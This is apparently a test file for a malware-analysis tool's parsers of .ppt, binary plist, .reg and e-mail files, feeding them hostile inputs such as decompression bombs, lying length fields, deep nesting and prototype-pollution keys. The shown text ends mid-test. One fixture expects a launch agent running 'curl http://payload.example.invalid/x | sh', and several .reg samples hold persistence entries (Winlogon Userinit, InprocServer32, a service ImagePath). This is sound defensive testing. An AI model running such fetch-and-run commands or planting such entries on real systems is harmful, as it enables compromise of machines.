'use strict';
// reader-counts.test.js — readers that run on the page's thread, where no
// timer can stop them, are bounded by counts of their own: the `.ppt`
// record walk, the binary plist reader, the e-mail MIME walk and the
// `.reg` reader. Each hostile input here is built by
// tests/helpers/reader-counts-builders.js. The readers are run alone (in a
// vm with a timeout, so a loop that does not end fails the test instead of
// hanging it), then through the Node build, whose report must say what was
// not listed or read.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const vm = require('node:vm');
const { loadModules } = require('../helpers/load-bundle.js');
const B = require('../helpers/reader-counts-builders.js');

const REPO = path.resolve(__dirname, '..', '..');
const LIMIT_MS = 10_000; // a hung loop fails here; the real costs are milliseconds

// Run `code` in `ctx` with `vars` set on it; a loop that does not end is
// stopped at LIMIT_MS and fails the test.
function run(ctx, code, vars) {
  Object.assign(ctx, vars || {});
  const out = vm.runInContext(code, ctx, { timeout: LIMIT_MS });
  // Values made in the vm have its prototypes: plain copies compare.
  return out && typeof out === 'object' ? JSON.parse(JSON.stringify(out)) : out;
}

// True when the plain object's prototype (in the vm) has none of the
// names the hostile files use as keys set to their values.
const PROTO_CLEAN_SRC = `() => { const P = Object.getPrototypeOf({});
  return Object.keys(P).length === 0 && P.constructor.name === 'Object' && typeof P.hasOwnProperty === 'function'
    && typeof P.toString === 'function' && Object.getPrototypeOf(P) === null; }`;

// ── .ppt ─────────────────────────────────────────────────────────────────────

const pptCtx = () => loadModules(['src/constants.js', 'src/renderers/ole-cfb-parser.js', 'src/renderers/ppt-renderer.js'],
  { expose: ['PptBinaryRenderer', 'OleCfbParser', 'PARSER_LIMITS'] });

test('ppt: a record length of 2^31 or more is unsigned, and the walk ends', () => {
  const ctx = pptCtx();
  assert.equal(ctx.PptBinaryRenderer._recLen(Uint8Array.of(0, 0, 0, 0, 0xF0, 0xFF, 0xFF, 0xFF), 0), 0xFFFFFFF0);
  assert.equal(ctx.PptBinaryRenderer._recLen(Uint8Array.of(0, 0, 0, 0, 0, 0, 0, 0x80), 0), 0x80000000);
  // A length of -16 read signed sends the walk back onto an empty atom
  // that leads to it again; the text before it is still read.
  const slides = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()))',
    { buf: new Uint8Array(B.pptBackwardsRecord()) });
  assert.deepEqual(JSON.parse(slides), [['Slide text before the record']]);
  // A thousand records, each a different step back when read signed.
  const neg = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()))',
    { buf: new Uint8Array(B.pptManyNegative(1000)) });
  assert.deepEqual(JSON.parse(neg), []);
});

test('ppt: 200,000 text records are read in one walk', () => {
  const ctx = pptCtx();
  const n = run(ctx, 'new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()).reduce((a, s) => a + s.length, 0)',
    { buf: new Uint8Array(B.pptManyTexts(200_000)) });
  assert.equal(n, 200_000);
});

test('ppt: the fallback walk over other streams ends too, and every cut of the stream reads', () => {
  const ctx = pptCtx();
  const rec = (ver, type, body, len) => B.pptRecord(ver, type, body, len);
  const doc = Buffer.concat([rec(0xF, 0x03E8, Buffer.alloc(0), 40), rec(0, 0x0FA8, Buffer.from('words')),
    rec(0, 0x0FA0, Buffer.from('wide', 'utf16le')), rec(0, 0x0FA8, Buffer.alloc(0)), rec(0, 0x0FA8, Buffer.alloc(0), 0xFFFFFFF0)]);
  // _extractTextFromStream: the walk the fallback uses.
  const texts = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extractTextFromStream(buf))', { buf: new Uint8Array(doc) });
  assert.deepEqual(JSON.parse(texts), ['words', 'wide']);
  for (let n = 0; n <= doc.length; n++) {
    run(ctx, 'new PptBinaryRenderer()._extractTextFromStream(buf); new PptBinaryRenderer()._extract({ streams: new Map([["powerpoint document", buf]]) })',
      { buf: new Uint8Array(doc.subarray(0, n)) });
  }
  // Every 32-bit length at one record, signed and unsigned edges.
  for (const len of [0x7FFFFFF8, 0x7FFFFFFF, 0x80000000, 0xFFFFFFF8, 0xFFFFFFFF, 0xFFFFFFF0]) {
    const d = Buffer.concat([rec(0, 0x0FA8, Buffer.alloc(0)), rec(0, 0x0FA8, Buffer.alloc(0), len), rec(0, 0x0FA8, Buffer.from('after'))]);
    run(ctx, 'new PptBinaryRenderer()._extractTextFromStream(buf)', { buf: new Uint8Array(d) });
  }
});

const pptAnalyseCtx = () => loadModules(['vendor/pako.min.js', 'src/constants.js', 'src/decompressor.js', 'src/renderers/ole-cfb-parser.js',
  'src/vba-utils.js', 'src/container-yara.js', 'src/ole-objects.js', 'src/renderers/ppt-renderer.js'],
  { expose: ['PptBinaryRenderer', 'OleCfbParser', 'OleObjects', 'PARSER_LIMITS'] });

// OleObjects.pptStorages over a presentation's PowerPoint Document
// stream: the storages found and what was not read.
function pptStorages(ctx, bytes) {
  return run(ctx, `(() => {
    const cfb = new OleCfbParser(buf).parse();
    const read = {};
    const t0 = Date.now();
    const out = OleObjects.pptStorages(cfb.streams.get('powerpoint document'), read);
    return { found: out.map(s => s.data.length), read, ms: Date.now() - t0 };
  })()`, { buf: new Uint8Array(bytes) });
}

test('ppt: an embedded object that inflates to gigabytes stops at its cap, and the stop is said', () => {
  const ctx = pptAnalyseCtx();
  // One record of 40 MiB of zeros: inflated to 32 MiB, no further.
  const one = pptStorages(ctx, B.pptZlibBomb(1, 40));
  assert.deepEqual(one.found, []);
  assert.equal(one.read.over, 1);
  // Five: two reach their caps (64 MiB in all), three are not inflated.
  const five = pptStorages(ctx, B.pptZlibBomb(5, 40));
  assert.equal(five.read.over, 2);
  assert.equal(five.read.notTried, 3);
  const f = run(ctx, `(() => { const f = new PptBinaryRenderer().analyzeForSecurity(buf.buffer); return f.incomplete; })()`,
    { buf: new Uint8Array(B.pptZlibBomb(5, 40)) });
  assert.equal(f.length, 1);
  assert.equal(f[0].severity, 'medium');
  assert.match(f[0].why, /^2 inflate past 32 MiB, the cap for one object, or past what is left of the 64 MiB all objects share; 3 more were not read \(objects are read up to 64, and up to 64 MiB inflated in all\)$/);
});

test('ppt: the walk counts the embedded objects it tries, not the ones that are compound files', () => {
  const ctx = pptAnalyseCtx();
  // 63 records that are not compound files, then one that is: found.
  assert.equal(pptStorages(ctx, B.pptJunkThenStorage(63)).found.length, 1);
  // 70 of them first: the storage is the 71st tried, past MAX_OBJECTS (64).
  const r = pptStorages(ctx, B.pptJunkThenStorage(70));
  assert.deepEqual(r.found, []);
  assert.equal(r.read.notTried, 7);
  const f = run(ctx, 'new PptBinaryRenderer().analyzeForSecurity(buf.buffer).incomplete', { buf: new Uint8Array(B.pptJunkThenStorage(70)) });
  assert.match(f.map(x => x.severity + ' ' + x.what + ' (' + x.why + ')').join(), /^medium embedded objects of the presentation were not read \(7 more were not read/);
});

test('ppt: a record that runs past the end of its stream is said, in the analysis and in the view', () => {
  const ctx = pptAnalyseCtx();
  const f = run(ctx, 'new PptBinaryRenderer().analyzeForSecurity(buf.buffer).incomplete', { buf: new Uint8Array(B.pptRecordPastStream()) });
  assert.equal(f.length, 1);
  assert.equal(f[0].severity, 'info');
  assert.match(f[0].what, /^the presentation was read only in part: a record runs past the end of its PowerPoint Document stream$/);
  assert.match(f[0].why, /^the record at byte 13 claims 4,294,967,295 bytes and the stream ends at byte \d[\d,]*; the records after it were not read$/);
  // The text walk the view draws from stops there and keeps where.
  const v = run(ctx, `(() => { const r = new PptBinaryRenderer(); const s = r._extract(new OleCfbParser(buf).parse()); return { s, cut: r._textCut }; })()`,
    { buf: new Uint8Array(B.pptRecordPastStream()) });
  assert.deepEqual(v.s, [['first']]);
  assert.equal(v.cut.at, 13);
  assert.equal(v.cut.len, 0xFFFFFFFF);
  // Encrypted, its records are not plain records: no claim of damage.
  const enc = run(ctx, 'new PptBinaryRenderer().analyzeForSecurity(buf.buffer).incomplete || []', { buf: new Uint8Array(B.pptRecordPastStream(true)) });
  assert.deepEqual(enc, []);
});

// ── Binary plist ─────────────────────────────────────────────────────────────

const plistCtx = () => {
  const ctx = loadModules(['src/constants.js', 'src/renderers/plist-renderer.js'], { expose: ['PlistRenderer', 'PARSER_LIMITS'] });
  vm.runInContext(`globalThis.PROTO_CLEAN = ${PROTO_CLEAN_SRC};`, ctx);
  return ctx;
};

// Parse `bytes`; the tree, the notes, its text and its strings.
function plist(ctx, bytes) {
  return run(ctx, `(() => {
    const p = new PlistRenderer();
    const notes = { limits: [], damage: [] };
    let root = null, error = null;
    try { root = p._parseBinaryPlist(buf, notes); } catch (e) { error = String(e && e.message || e); }
    const strings = [];
    let text = '', height = 0, nodes = 0;
    if (root) {
      p._collectStrings(root, strings);
      text = p._toText(root);
      const walk = (n, d) => { nodes++; if (d > height) height = d; if (!n) return;
        for (const k of (n._items || [])) walk(k, d + 1);
        for (const e of (n._entries || [])) walk(e.value, d + 1); };
      walk(root, 1);
    }
    return { rootValue: root && root._value, notes, error, textLength: text.length, text: text.length < 5000 ? text : text.slice(-300), strings: strings.length, chars: strings.join('').length, height, nodes };
  })()`, { buf: new Uint8Array(bytes) });
}

test('plist: a count larger than the bytes that must hold its items is cut to them, and said', () => {
  const ctx = plistCtx();
  const r = plist(ctx, B.bplistArrayLying(100));
  assert.equal(r.error, null);
  // The items read from the bytes that are there name objects past the
  // table too: said once, with the count.
  assert.equal(r.notes.damage.length, 2);
  assert.match(r.notes.damage.join('\n'), /declares 429,496,729,601 items, the bytes before the offset table hold 149/);
  assert.match(r.notes.damage.join('\n'), /^\d+ references name objects past the 101 of its offset table$/m);
  // A dict, a string, data and a UTF-16 string that each claim 2^32 items.
  for (const kind of [0xD, 0x5, 0x4, 0x6, 0xA, 0xC]) {
    const obj = Buffer.concat([Buffer.from([(kind << 4) | 0xF, 0x12]), B.uintBE(0xFFFFFFFF, 4), Buffer.from('abcdef')]);
    const q = plist(ctx, B.bplist([obj]));
    assert.equal(q.error, null, 'kind ' + kind);
    assert.match(q.notes.damage.join(), /declares 4,294,967,295 items/, 'kind ' + kind);
  }
});

test('plist: objects named again by reference are listed within a budget (2^30 and 2^60 nodes)', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  for (const n of [30, 31]) {
    const bytes = B.bplistSharedRefs(n);
    const r = plist(ctx, bytes);
    assert.equal(r.error, null);
    assert.ok(r.nodes <= bytes.length * 2 + L.MAX_ENTRIES + 64, `${r.nodes} nodes`);
    assert.match(r.notes.limits.join(), /listed again each time, until the repeats add [\d,]+ nodes .*more references? (was|were) not listed/);
  }
  // Deeper than MAX_DEPTH: the depth stops it first.
  const deep = plist(ctx, B.bplistSharedRefs(60));
  assert.ok(deep.height <= L.MAX_DEPTH + 2, `height ${deep.height}`);
  assert.match(deep.notes.limits.join(), /nested deeper than 32 levels/);
});

test('plist: a long string named again and again is listed within its character budget', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  const bytes = B.bplistSharedString(1_000_000, 1000);
  const r = plist(ctx, bytes);
  assert.equal(r.error, null);
  assert.ok(r.chars <= 1_000_000 + 8 * bytes.length + L.PLIST_TEXT_CHARS, `${r.chars} characters`);
  assert.match(r.notes.limits.join(), /characters of text; \d+ more references were not listed/);
  // The text view stops at its own cap and says so.
  assert.ok(r.textLength <= L.PLIST_TEXT_CHARS + 200, `${r.textLength}`);
  assert.match(r.text, /the text stops here: at most 4,194,304 characters/);
});

test('plist: objects that overlap, offsets outside the objects, a lying trailer', () => {
  const ctx = plistCtx();
  const ovBytes = B.bplistOverlap(200_000, 1);
  const ov = plist(ctx, ovBytes);
  assert.equal(ov.error, null);
  // Read once each, at most twice the file; named again, the repeat budget.
  assert.ok(ov.chars <= 10 * ovBytes.length + ctx.PARSER_LIMITS.PLIST_TEXT_CHARS, `${ov.chars}`);
  assert.match(ov.notes.damage.join(), /its objects overlap/);
  // The trailer claims 2^40 objects and the top object 2^40.
  const objs = [B.bpArray([1]), B.bpAscii('x')];
  const lying = plist(ctx, B.bplist(objs, { count: 2 ** 40 }));
  assert.equal(lying.error, null);
  assert.match(lying.notes.damage.join(), /declares 1,099,511,627,776 objects, but its offset table holds 2/);
  const top = plist(ctx, B.bplist(objs, { top: 2 ** 40 }));
  assert.equal(top.rootValue, '(invalid ref)');
  // The offset table placed at the trailer, inside the header, past the end.
  for (const at of [0, 3, 8, 2 ** 33]) {
    const r = plist(ctx, B.bplist(objs, { tableAt: at }));
    assert.match(String(r.error), /offset table|too short/, `tableAt ${at}`);
  }
  // An offset that points past the objects, into the table or the trailer.
  const bad = Buffer.from(B.bplist(objs));
  const tableAt = Number(bad.readBigUInt64BE(bad.length - 8));
  bad.writeUInt32BE(tableAt + 2, tableAt + 4);
  const b = plist(ctx, bad);
  assert.equal(b.error, null);
  assert.match(b.notes.damage.join(), /outside the bytes that hold objects/);
});

test('plist: nesting a hundred thousand deep, a ring of arrays, a million entries', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  const deep = plist(ctx, B.bplistDepth(100_000));
  assert.equal(deep.error, null);
  assert.ok(deep.height <= L.MAX_DEPTH + 2, `height ${deep.height}`);
  assert.match(deep.notes.limits.join(), /1 object nested deeper than 32 levels was not read/);
  const ring = plist(ctx, B.bplistCycle(10));
  assert.equal(ring.error, null);
  assert.match(ring.text, /\(circular ref\)/);
  // A million distinct strings in one array: read (1,000,001 objects is
  // past the reader's object cap, so 999,999).
  const big = plist(ctx, B.bplistArray(999_999));
  assert.equal(big.error, null);
  assert.equal(big.strings, 999_999);
  assert.deepEqual(big.notes, { limits: [], damage: [] });
});

test('plist: cut at every byte and every trailer byte changed, the reader ends with a tree or an error', () => {
  const ctx = plistCtx();
  const whole = B.bplistProtoKeys();
  for (let n = 0; n <= whole.length; n++) plist(ctx, whole.subarray(0, n));
  for (let i = whole.length - 32; i < whole.length; i++) {
    for (const v of [0, 1, 7, 8, 9, 0x7F, 0x80, 0xFF]) {
      const m = Buffer.from(whole); m[i] = v;
      plist(ctx, m);
    }
  }
  const fixture = fs.readFileSync(path.join(REPO, 'examples/macos-system/example-binary.plist'));
  for (let n = 40; n <= fixture.length; n++) plist(ctx, fixture.subarray(0, n));
});

test('plist: keys named __proto__ and constructor are keys, and a launch agent behind them is read', () => {
  const ctx = plistCtx();
  const r = run(ctx, `(() => {
    const p = new PlistRenderer();
    const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    return { keys: root._entries.map(e => e.key), args: p._getValue(root, 'ProgramArguments')._items.map(i => i._value),
      cls: p._classify(root, 'x.plist').type, text: p._toText(root), proto: Object.getPrototypeOf(root) === Object.getPrototypeOf({}),
      clean: PROTO_CLEAN() };
  })()`, { buf: new Uint8Array(B.bplistProtoKeys()) });
  assert.deepEqual(r.keys, ['__proto__', 'constructor', 'toString', 'hasOwnProperty', 'Label', 'ProgramArguments', 'RunAtLoad']);
  assert.deepEqual(r.args, ['/bin/sh', '-c', 'curl http://payload.example.invalid/x | sh']);
  assert.equal(r.cls, 'launchagent');
  assert.ok(r.proto && r.clean);
  assert.match(r.text, /^\{\n {2}__proto__ = polluted-__proto__\n {2}constructor = polluted-constructor\n/);
});

test('plist: the text view writes what it always wrote', () => {
  const ctx = plistCtx();
  const t = run(ctx, `new PlistRenderer()._toText({ _type: 'dict', _entries: [
    { key: 'a', value: { _type: 'array', _items: [{ _type: 'string', _value: '  x' }, { _type: 'dict', _entries: [] }, null] } },
    { key: 'b', value: { _type: 'data', _value: 'QUJD', _byteLength: 3 } },
    { key: 'c', value: { _type: 'dict', _entries: [{ key: 'd', value: { _type: 'integer', _value: 4 } }] } },
    { key: 'e', value: { _type: 'array', _items: [] } } ] })`);
  assert.equal(t, '{\n  a = [\n      x\n    {}\n    (null)\n  ]\n  b = <data> QUJD (3 bytes)\n  c = {\n    d = 4\n  }\n  e = []\n}');
});

test('plist: a key that is data, a number or a date is charged what it writes, and data is written as its preview', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  // 300 keys naming one 64 KiB data object: 26 million characters when
  // each key was its whole Base64.
  const bytes = B.bplistDataKey(65536, 300);
  const r = plist(ctx, bytes);
  assert.equal(r.error, null);
  assert.ok(r.chars <= 8 * bytes.length + L.PLIST_TEXT_CHARS, `${r.chars} characters`);
  const keys = run(ctx, `(() => { const p = new PlistRenderer(); const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    return root._entries.slice(0, 2).map(e => e.key); })()`, { buf: new Uint8Array(bytes) });
  assert.equal(keys[0], '<data> ' + 'QUFB'.repeat(20) + '… (65536 bytes)');
  // Past the budget a repeated key is cut, and that is said.
  const many = B.bplistDataKey(65536, 60_000);
  const m = plist(ctx, many);
  assert.ok(m.chars <= 8 * many.length + L.PLIST_TEXT_CHARS + 200, `${m.chars} characters`);
  assert.match(m.notes.limits.join(), /listed again each time, until the repeats add [\d,]+ (characters of text|nodes)/);
  // Numbers and dates as keys are charged too: a million of them cost
  // what they write, within the same budget.
  for (const kind of ['int', 'date', 'real']) {
    const kb = B.bplistLeafKey(kind, 500_000);
    const k = plist(ctx, kb);
    assert.equal(k.error, null, kind);
    assert.ok(k.chars <= 8 * kb.length + L.PLIST_TEXT_CHARS + 64, `${kind}: ${k.chars}`);
  }
});

test('plist: a key is cut in the tree view as a string value is', () => {
  const ctx = plistCtx();
  assert.equal(ctx.PlistRenderer._cutKey('k'.repeat(500)), 'k'.repeat(500));
  assert.equal(ctx.PlistRenderer._cutKey('k'.repeat(501)), 'k'.repeat(500) + '…');
});

test('plist: references and offsets of 1 to 8 bytes are read as Python\'s plistlib reads them', () => {
  const ctx = plistCtx();
  for (const rs of [1, 2, 3, 4, 5, 6, 7, 8]) {
    for (const os of [1, 2, 3, 4, 5, 6, 7, 8]) {
      const r = run(ctx, `(() => { const p = new PlistRenderer(); const notes = { limits: [], damage: [] };
        const root = p._parseBinaryPlist(buf, notes);
        return { notes, keys: root._entries.map(e => e.key), args: p._getValue(root, 'ProgramArguments')._items.map(i => i._value), cls: p._classify(root, 'a.plist').type }; })()`,
        { buf: new Uint8Array(B.bplistLaunchAgent(rs, os)) });
      const k = `refs ${rs}, offsets ${os}`;
      assert.deepEqual(r.notes, { limits: [], damage: [] }, k);
      assert.deepEqual(r.keys, ['Label', 'ProgramArguments', 'RunAtLoad'], k);
      assert.deepEqual(r.args, ['/bin/sh', '-c', 'echo hi > /tmp/x'], k);
      assert.equal(r.cls, 'launchagent', k);
    }
  }
  assert.equal(run(ctx, 'new PlistRenderer()._readSizedInt(Uint8Array.of(1, 2, 3, 4, 5, 6, 7), 0, 7)'), 0x01020304050607);
  assert.equal(run(ctx, 'new PlistRenderer()._readSizedInt(Uint8Array.of(1, 2, 3), 0, 3)'), 0x010203);
});

test('plist: references past the table, a top object past it, no objects: each said once, with a count', () => {
  const ctx = plistCtx();
  const bad = plist(ctx, B.bplistBadRefs(100_000));
  assert.deepEqual(bad.notes.damage, ['100,000 references name objects past the 2 of its offset table']);
  // A stub is one shared node, and is not text of the file.
  assert.equal(bad.strings, 0);
  assert.equal(run(ctx, `(() => { const r = new PlistRenderer()._parseBinaryPlist(buf, { limits: [], damage: [] }); return new Set(r._items).size; })()`,
    { buf: new Uint8Array(B.bplistBadRefs(1000)) }), 1);
  const top = plist(ctx, B.bplistLaunchAgent(1, 1, { top: 10 }));
  assert.deepEqual(top.notes.damage, ['its top object is number 10, past the 10 objects of its offset table']);
  const none = plist(ctx, B.bplistLaunchAgent(1, 1, { count: 0 }));
  assert.deepEqual(none.notes.damage, ['it holds no objects']);
  // Repeats past the budget are one stub, shared: memory in proportion to
  // the references, never a string each.
  const cut = run(ctx, `(() => { const r = new PlistRenderer()._parseBinaryPlist(buf, { limits: [], damage: [] }); return { kinds: new Set(r._items.filter(x => x._stub)).size, stubs: r._items.filter(x => x._stub).length }; })()`,
    { buf: new Uint8Array(B.bplistCutRepeats(300_000, 100)) });
  assert.equal(cut.kinds, 1);
  assert.ok(cut.stubs > 200_000, `${cut.stubs}`);
});

// ── .reg ─────────────────────────────────────────────────────────────────────

const regCtx = () => loadModules(['src/constants.js', 'src/renderers/reg-renderer.js'],
  { expose: ['RegRenderer', 'PARSER_LIMITS', 'IOC', 'lfNormalize'] });

function regAnalyse(ctx, bytes) {
  return run(ctx, `(() => {
    const r = new RegRenderer();
    const f = r.analyzeForSecurity(buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength), 'x.reg');
    const text = lfNormalize(r._decodeText(buf));
    const rows = (f.interestingStrings || []).concat(f.externalRefs || []);
    return {
      risk: f.risk, incomplete: f.incomplete || [],
      counts: (f.externalRefs.find(x => /registry key\\(s\\)/.test(x.url)) || {}).url,
      rows: rows.length,
      located: (f.interestingStrings || []).map(x => ({ type: x.type, url: x.url, at: x._sourceOffset === undefined ? null : text.substr(x._sourceOffset, x._sourceLength) })),
    };
  })()`, { buf: new Uint8Array(bytes) });
}

test('reg: a hundred thousand keys are read in linear time; 2,000 listed, the rest counted and said', () => {
  const ctx = regCtx();
  const t0 = Date.now();
  const r = regAnalyse(ctx, B.regKeys(100_000));
  const ms = Date.now() - t0;
  assert.ok(ms < LIMIT_MS, `${ms} ms`);
  assert.equal(r.counts, '100000 registry key(s), 100000 value(s), 0 deletion(s)');
  assert.equal(r.located.filter(x => x.type === 'Registry Key').length, ctx.PARSER_LIMITS.REG_MAX_LISTED);
  assert.equal(r.incomplete.length, 1);
  assert.equal(r.incomplete[0].severity, 'info');
  assert.match(r.incomplete[0].why, /98,000 more keys not listed \(the listing stops at 2,000\); 98,000 more values not listed/);
});

test('reg: each indicator\'s place is its own line, in the text the view shows (CRLF, UTF-16, continued lines)', () => {
  const ctx = regCtx();
  const text = [
    'Windows Registry Editor Version 5.00',
    '; HKEY_CURRENT_USER\\Software\\Run\\Later and C:\\\\Tools\\\\a.exe mentioned first in a comment',
    '',
    '[HKEY_CURRENT_USER\\Software\\Run\\Later\\Sub]',
    '[HKEY_CURRENT_USER\\Software\\Run\\Later]',
    '"__proto__"="C:\\\\Tools\\\\a.exe"',
    '"constructor"="\\\\\\\\host.example.invalid\\\\share\\\\b.dll"',
    '"hasOwnProperty"=hex(2):43,00,3a,00,\\',
    '  5c,00,00,00',
    '"Long"="C:\\\\Program Files\\\\x\\\\y.exe \\',
    '  --flag"',
    '@="rundll32.exe c.dll,Entry"',
    '',
  ];
  for (const nl of ['\r\n', '\n', '\r\n\r']) {
    for (const utf16 of [false, true]) {
      const r = regAnalyse(ctx, B.regText(text.join(nl), utf16));
      const where = new Map(r.located.map(x => [x.type + ' ' + x.url, x.at]));
      // The reader's own indicators. pushIOC adds the server of a UNC
      // path beside it (emitUncHost) with no place of its own.
      for (const x of r.located) {
        if (x.type === 'Hostname' && x.url === 'host.example.invalid') continue;
        const k = `${x.type} ${x.url} (${JSON.stringify(nl)}, utf16 ${utf16})`;
        assert.ok(x.at !== null, `${k}: no place`);
        assert.ok(x.at === x.url || x.at === x.url.replace(/\\/g, '\\\\'), `${k}: ${JSON.stringify(x.at)}`);
      }
      assert.ok(where.has('Registry Key HKEY_CURRENT_USER\\Software\\Run\\Later'));
      assert.ok(where.has('File Path C:\\Tools\\a.exe'));
      assert.ok(where.has('UNC Path \\\\host.example.invalid\\share\\b.dll'));
      assert.ok(where.has('Hostname host.example.invalid'));
      assert.ok(where.has('Process rundll32.exe'));
    }
  }
  // Prototype names as value names did not reach Object.prototype.
  assert.equal(run(ctx, `(${PROTO_CLEAN_SRC})()`), true);
});

test('reg: hostile lines (a key with no end, a continuation a hundred thousand lines long, a megabyte value)', () => {
  const ctx = regCtx();
  const cases = [
    'Windows Registry Editor Version 5.00\r\n' + '[HKEY_CURRENT_USER\\'.repeat(100_000),
    'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\A]\r\n"v"=hex:' + '00,\\\r\n'.repeat(100_000) + '00\r\n',
    'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\A]\r\n"v"="' + 'C:\\\\'.repeat(250_000) + '"\r\n',
    'Windows Registry Editor Version 5.00\r\n' + '[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\s]\r\n"ImagePath"="cmd.exe /c x"\r\n'.repeat(30_000),
  ];
  for (const c of cases) {
    const t0 = Date.now();
    regAnalyse(ctx, Buffer.from(c, 'utf8'));
    assert.ok(Date.now() - t0 < LIMIT_MS);
  }
  // Thirty thousand copies of one suspicious key and value: one warning
  // each (they are told apart before the cap), the keys counted, said.
  const r = regAnalyse(ctx, Buffer.from(cases[3], 'utf8'));
  assert.equal(r.risk, 'critical');
  assert.match(r.incomplete.map(x => x.why).join(), /^28,000 more keys not listed \(the listing stops at 2,000\); 28,000 more values not listed/);
});

test('reg: an indicator is placed in the data it came from, never in the value\'s name', () => {
  const ctx = regCtx();
  const text = ['Windows Registry Editor Version 5.00', '', '[HKEY_CURRENT_USER\\Software\\Example\\Key]',
    '"C:\\\\Users\\\\Public\\\\a.exe"="C:\\\\Users\\\\Public\\\\a.exe"',
    '"b.exe"="C:\\\\Tools\\\\b.exe"',
    '"\\\\\\\\h.example.invalid\\\\s"="\\\\\\\\h.example.invalid\\\\s"',
    '"x"=hex(2):43,00,\\', '  3a,00', '"c.exe \\', 'tail"="c:\\\\x\\\\c.exe"', ''];
  for (const nl of ['\r\n', '\n']) {
    const raw = text.join(nl);
    const r = regAnalyse(ctx, Buffer.from(raw, 'utf8'));
    const norm = raw.replace(/\r\n/g, '\n');
    for (const x of r.located) {
      if (x.type === 'Registry Key' || (x.type === 'Hostname' && x.url === 'h.example.invalid')) continue;
      const k = `${x.type} ${x.url} (${JSON.stringify(nl)})`;
      assert.ok(x.at !== null, `${k}: no place`);
      // The place is after the line's '"=': in the data.
      const where = run(ctx, `(() => { const r = new RegRenderer(); const f = r.analyzeForSecurity(buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength), 'x.reg');
        return f.interestingStrings.filter(s => s.type === t && s.url === u).map(s => s._sourceOffset); })()`,
        { buf: new Uint8Array(Buffer.from(raw, 'utf8')), t: x.type, u: x.url });
      const lineStart = norm.lastIndexOf('\n', where[0]) + 1;
      const eq = norm.indexOf('"=', lineStart);
      assert.ok(where[0] > eq, `${k}: placed at ${where[0]}, in the name (data from ${eq + 2})`);
    }
    assert.ok(r.located.some(x => x.type === 'Process' && x.url === 'a.exe'));
    assert.ok(r.located.some(x => x.type === 'Process' && x.url === 'b.exe'));
  }
});

test('reg: warnings are told apart before the cap, the most severe kept, and the cap never lowers the tier', () => {
  const ctx = regCtx();
  const HDR = 'Windows Registry Editor Version 5.00\r\n\r\n';
  const highs = ['[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon]\r\n"Userinit"="C:\\\\Windows\\\\system32\\\\userinit.exe,C:\\\\Users\\\\Public\\\\upd.exe"\r\n',
    '[HKEY_CURRENT_USER\\Software\\Classes\\CLSID\\{00000000-1111-2222-3333-444444444444}\\InprocServer32]\r\n@="C:\\\\Users\\\\Public\\\\x.dll"\r\n'].join('');
  // 3,000 copies of one suspicious key, then two more high warnings.
  const same = regAnalyse(ctx, Buffer.from(HDR + '[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\P]\r\n'.repeat(3000) + highs, 'utf8'));
  const sameRows = run(ctx, `(() => new RegRenderer()._analyze(new RegRenderer()._decodeText(buf)).warnings.map(w => w.sev + ' ' + w.label))()`,
    { buf: new Uint8Array(Buffer.from(HDR + '[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\P]\r\n'.repeat(3000) + highs, 'utf8')) });
  assert.equal(sameRows.filter(w => /^high Suspicious/.test(w)).length, 4, sameRows.join('\n'));
  assert.equal(same.risk, 'critical');
  // 2,500 distinct medium deletions, then the high ones: the highs are
  // kept, mediums give way, and what was not listed is said.
  const del = HDR + Array.from({ length: 2500 }, (_, i) => `[-HKEY_CURRENT_USER\\Software\\Pad\\k${i}]\r\n`).join('') + highs;
  const rows = run(ctx, `(() => new RegRenderer()._analyze(new RegRenderer()._decodeText(buf)).warnings.map(w => w.sev + ' ' + w.label))()`,
    { buf: new Uint8Array(Buffer.from(del, 'utf8')) });
  assert.equal(rows.filter(w => /^high Suspicious (registry key|value)/.test(w)).length, 3, rows.filter(w => /^high/.test(w)).join('\n'));
  const d = regAnalyse(ctx, Buffer.from(del, 'utf8'));
  assert.equal(d.risk, 'critical');
  assert.match(d.incomplete.map(x => x.why).join(), /503 more warnings about single keys or values not listed \(the list stops at 2,000, the most severe kept\)/);
});

// ── E-mail ───────────────────────────────────────────────────────────────────

const emlCtx = () => loadModules(['src/constants.js', 'src/renderer-helpers.js', 'src/inner-files.js', 'src/renderers/eml-renderer.js'],
  { expose: ['EmlRenderer', 'PARSER_LIMITS'] });

function emlParse(ctx, bytes) {
  return run(ctx, `(() => {
    const e = new EmlRenderer()._parse(new TextDecoder().decode(buf));
    return { read: e.read, names: e.attachments.map(a => a.filename), limits: EmlRenderer.readLimits(e), unterminated: !!e.unterminated };
  })()`, { buf: new Uint8Array(bytes) });
}

test('eml: MIME parts nested a hundred thousand deep stop at MAX_DEPTH, said', () => {
  const ctx = emlCtx();
  const r = emlParse(ctx, B.emlMimeDepth(100_000));
  assert.ok(r.read.deep >= 1);
  assert.ok(r.read.parts <= ctx.PARSER_LIMITS.MAX_ENTRIES);
  assert.match(r.limits.join(), /nest more than 32 levels deep/);
  // Boundaries that are not prefixes of each other: an attachment 31
  // levels down is listed, one 40 levels down is not, and that is said.
  const leaf = 'Content-Type: application/octet-stream; name="deep.ps1"\r\nContent-Disposition: attachment; filename="deep.ps1"\r\n\r\nWrite-Host deep\r\n';
